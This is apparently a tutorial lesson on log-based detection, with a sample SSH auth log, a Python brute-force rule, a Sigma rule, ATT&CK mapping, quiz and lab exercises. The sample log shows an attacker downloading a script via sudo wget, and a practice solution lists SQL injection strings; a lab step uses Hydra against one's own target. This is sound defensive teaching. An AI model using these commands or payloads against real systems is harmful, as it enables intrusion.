---
id: log-detection-rules
title: Logs and detection rules, catching an attack as it happens
lang: en
minutes: 35
tags: [security, logs, detection, siem, mitre-attack]
prereqs: [linux-shell]
---

## Learn

Attackers leave traces. A failed login, a strange command, a download from an unknown server: each one is a line in a log. Detection is the job of collecting those lines in one place and writing rules that raise an alert when a pattern looks like an attack.

This lesson uses an SSH login log and plain Python, so you see exactly what a rule does. Tools like Wazuh, the Elastic stack and Splunk do the same at scale.

### Where the logs come from

A Linux server writes logins and sudo use to `/var/log/auth.log` on Debian and Ubuntu, or to the systemd journal. A web server writes one line per request to its access log. Cloud accounts write an audit log of every API call.

A **SIEM**, short for security information and event management, collects all those logs, parses them into fields and runs rules on them. An **agent** on each server ships the lines to it.

```mermaid
flowchart LR
  S["servers: auth.log, journal"] --> A["agent ships lines"]
  W["web app: access log"] --> A
  C["cloud: audit log"] --> A
  A --> P["SIEM parses fields"]
  P --> R["rules run on every event"]
  R --> AL["alert to a person"]
```

<p class="caption">Logs only help once they are in one place, parsed into fields and checked by rules.</p>

### Reading an auth log

Here are a few lines from a server called web1. Each shows the time, the host, the program and the message.

```
Dec 14 02:11:03 web1 sshd[2101]: Failed password for root from 203.0.113.45 port 51122 ssh2
Dec 14 02:11:05 web1 sshd[2101]: Failed password for root from 203.0.113.45 port 51122 ssh2
Dec 14 02:11:08 web1 sshd[2103]: Failed password for invalid user admin from 203.0.113.45 port 51130 ssh2
Dec 14 02:11:10 web1 sshd[2103]: Failed password for invalid user test from 203.0.113.45 port 51130 ssh2
Dec 14 02:11:13 web1 sshd[2105]: Failed password for root from 203.0.113.45 port 51141 ssh2
Dec 14 02:11:15 web1 sshd[2105]: Failed password for ubuntu from 203.0.113.45 port 51141 ssh2
Dec 14 02:11:19 web1 sshd[2107]: Accepted password for ubuntu from 203.0.113.45 port 51150 ssh2
Dec 14 02:12:02 web1 sudo:   ubuntu : TTY=pts/0 ; PWD=/home/ubuntu ; USER=root ; COMMAND=/usr/bin/wget http://203.0.113.45/x.sh
Dec 14 08:30:41 web1 sshd[3300]: Failed password for sami from 198.51.100.7 port 40022 ssh2
Dec 14 08:30:52 web1 sshd[3300]: Accepted password for sami from 198.51.100.7 port 40022 ssh2
```

"invalid user" means the name does not exist on the machine. Guessing names like admin and test is typical of a scanner. The sudo line shows the user ubuntu running a download as root.

A first look needs no tools beyond the shell. This counts failed logins per address:

```bash
grep "Failed password" auth.log | grep -oE "from [0-9.]+" | sort | uniq -c | sort -rn
```

Output:

```
      6 from 203.0.113.45
      1 from 198.51.100.7
```

<details><summary>Check yourself: sami failed once, then logged in 11 seconds later. Is that an attack?</summary>

Almost certainly not. One typo followed by a success is normal. A rule that fires on every single failure would bury you in noise.

</details>

### What makes a good rule

A **detection rule** is a condition on events plus what to do when it matches. Good rules are specific enough to stay quiet on normal days and broad enough to catch the attack in its variants.

Two kinds cover most needs. A single-event rule matches one line, like "sudo runs wget". A threshold rule counts events in a time window, like "5 failed logins from one address in 60 seconds".

A **false positive** is an alert with no attack behind it. A **false negative** is an attack with no alert. Every threshold trades one against the other, so you test rules on real attacks and on normal days.

### Worked example: a brute-force rule

Task: raise an alert when one address fails 5 logins within 60 seconds. Raise a louder one if that address then logs in.

Step 1, parse each line into time, user and address with a regular expression.

Step 2, keep a list of recent failure times per address. Drop the ones older than 60 seconds.

Step 3, alert when the list reaches 5. On a successful login, check the same list.

```python
import re
from datetime import datetime

FAILED = re.compile(r"^(\w+ +\d+ [\d:]+) .*Failed password for (?:invalid user )?(\S+) from (\S+)")
ACCEPTED = re.compile(r"^(\w+ +\d+ [\d:]+) .*Accepted password for (\S+) from (\S+)")

def when(stamp):
    return datetime.strptime("2026 " + stamp, "%Y %b %d %H:%M:%S")

WINDOW, LIMIT = 60, 5
failures = {}  # ip -> list of times

for line in open("auth.log"):
    if m := FAILED.match(line):
        t, user, ip = when(m[1]), m[2], m[3]
        recent = [x for x in failures.get(ip, []) if (t - x).total_seconds() <= WINDOW]
        recent.append(t)
        failures[ip] = recent
        if len(recent) == LIMIT:
            print("ALERT brute force", ip, "at", m[1])
    elif m := ACCEPTED.match(line):
        t, user, ip = when(m[1]), m[2], m[3]
        recent = [x for x in failures.get(ip, []) if (t - x).total_seconds() <= WINDOW]
        if len(recent) >= LIMIT:
            print("ALERT login after brute force", user, ip, "at", m[1])
```

Output:

```
ALERT brute force 203.0.113.45 at Dec 14 02:11:13
ALERT login after brute force ubuntu 203.0.113.45 at Dec 14 02:11:19
```

Check the result. The fifth failure from 203.0.113.45 is at 02:11:13, exactly when the first alert fires.

sami's single failure raises nothing. The second alert is the one that matters: a guess worked, so someone now has a shell.

```mermaid
xychart-beta
  title "Failed logins from 203.0.113.45 (running count)"
  x-axis ["02:11:03", ":05", ":08", ":10", ":13", ":15"]
  y-axis "Failures in last 60 s" 0 --> 6
  line [1, 2, 3, 4, 5, 6]
  line [5, 5, 5, 5, 5, 5]
```

<p class="caption">The rule fires where the count line meets the threshold line of 5.</p>

<details><summary>Check yourself: the attacker slows down to one guess every 20 seconds. What happens to this rule?</summary>

Only 3 or 4 failures fit in any 60-second window, so it never fires. Add a second rule with a longer window, like 20 failures in an hour, to catch slow guessing.

</details>

### Writing it as a Sigma rule

**Sigma** is a shared YAML format for detection rules. You write the rule once and convert it for Splunk, Elastic or another SIEM. Here is a single-event rule for the sudo line above.

```yaml
title: Sudo used to download a file
status: experimental
description: A user ran wget or curl as root through sudo
logsource:
  product: linux
  service: sudo
detection:
  keywords:
    - 'COMMAND=/usr/bin/wget'
    - 'COMMAND=/usr/bin/curl'
  condition: keywords
falsepositives:
  - Admins who install software by hand
level: medium
tags:
  - attack.command_and_control
  - attack.t1105
```

The `falsepositives` field is honest documentation. The person who gets the alert knows what normal causes to rule out first.

### Mapping to MITRE ATT&CK

**MITRE ATT&CK** is a public catalogue of attacker techniques, each with an id. Tagging rules with ids shows which techniques you can detect and which you can't.

The attack in this log maps to four techniques:

- T1110.001, Password Guessing: the failed logins
- T1078, Valid Accounts: the successful login as ubuntu
- T1548.003, Sudo and Sudo Caching: running a command as root
- T1105, Ingress Tool Transfer: downloading x.sh from the attacker's server

### Common mistakes

- Alerting on every single event, so real alerts drown in noise and people stop reading them.
- Writing rules but never testing them against a real attack in your lab.
- Shipping logs without checking the time zone. Timelines from two servers then disagree.
- Keeping logs only on the attacked server. An attacker with root can delete them.

In one sentence: collect logs in one place, write rules for attacker behaviour with few false alarms, and prove each rule in your lab.

## Key points

- auth.log records failed and accepted logins and every sudo command
- A SIEM collects, parses and checks logs from every source
- Rules match one event or count events in a time window
- Every threshold trades false positives against missed attacks
- Sigma is a shared format, so one rule works in many SIEMs
- MITRE ATT&CK ids show which attacker techniques you can detect

## Explain it back

Walk through the log above as if you were on call. Say which line raises the first alert, which line is the real emergency, and what the attacker did next.

## Cards

Q: Where does Ubuntu log SSH logins and sudo use?
A: In /var/log/auth.log, or in the systemd journal.

Q: What does a SIEM do?
A: It collects logs from many sources, parses them into fields and runs detection rules on them.

Q: What is a threshold rule?
A: A rule that counts matching events in a time window and fires when the count reaches a limit.

Q: What is a false positive in detection?
A: An alert that fires with no attack behind it.

Q: What is Sigma?
A: A YAML format for detection rules that can be converted for many SIEMs.

Q: What is MITRE ATT&CK?
A: A public catalogue of attacker techniques with ids, used to tag rules and find gaps in coverage.

## Quiz

### Which alert should get the fastest response?
- [ ] 6 failed logins from one address
- [x] A successful login from an address that just failed 6 times
- [ ] One failed login from a known employee
> The success means a guess worked and the attacker is now on the machine.

### Why ship logs to a separate server instead of keeping them on each machine?
- [ ] It makes the disk faster
- [x] An attacker with root on a machine can delete its local logs
- [ ] Logs cannot be read on the machine that wrote them
> The evidence of an attack is the first thing a careful attacker removes.

### A brute-force rule uses 5 failures in 60 seconds. An attacker tries once every 30 seconds. What happens?
- [x] The rule never fires
- [ ] The rule fires after 5 tries
- [ ] The rule fires after 2 tries
> At most 3 failures fall in any 60-second window. A longer window catches slow guessing.

## Practice

1. Change the Python rule so it also reports how many different user names the address tried.
   <details><summary>Solution</summary>Store pairs of time and user instead of times alone. When the alert fires, print `len({u for _, u in recent})`. For 203.0.113.45 at 02:11:13 it prints 3: root, admin and test.</details>
2. Write a rule in words for the web access log that catches SQL injection attempts. What false positives would you expect?
   <details><summary>Solution</summary>Match requests whose query string contains patterns like `' OR 1=1`, `UNION SELECT` or `--` after a quote, decoded from URL encoding first. Expect false positives from search boxes where users type quotes, and from security scanners your own team runs.</details>
3. In your lab, install Wazuh or the Elastic stack, run Hydra against your target's SSH, and check that an alert appears. Then lower the guess rate until it stops appearing.
   <details><summary>Solution</summary>Send the target's auth.log with the agent. Run Hydra against your own target only. Find the built-in SSH brute-force rule and note its threshold. When slow guessing slips through, add a rule with a longer window and test again.</details>
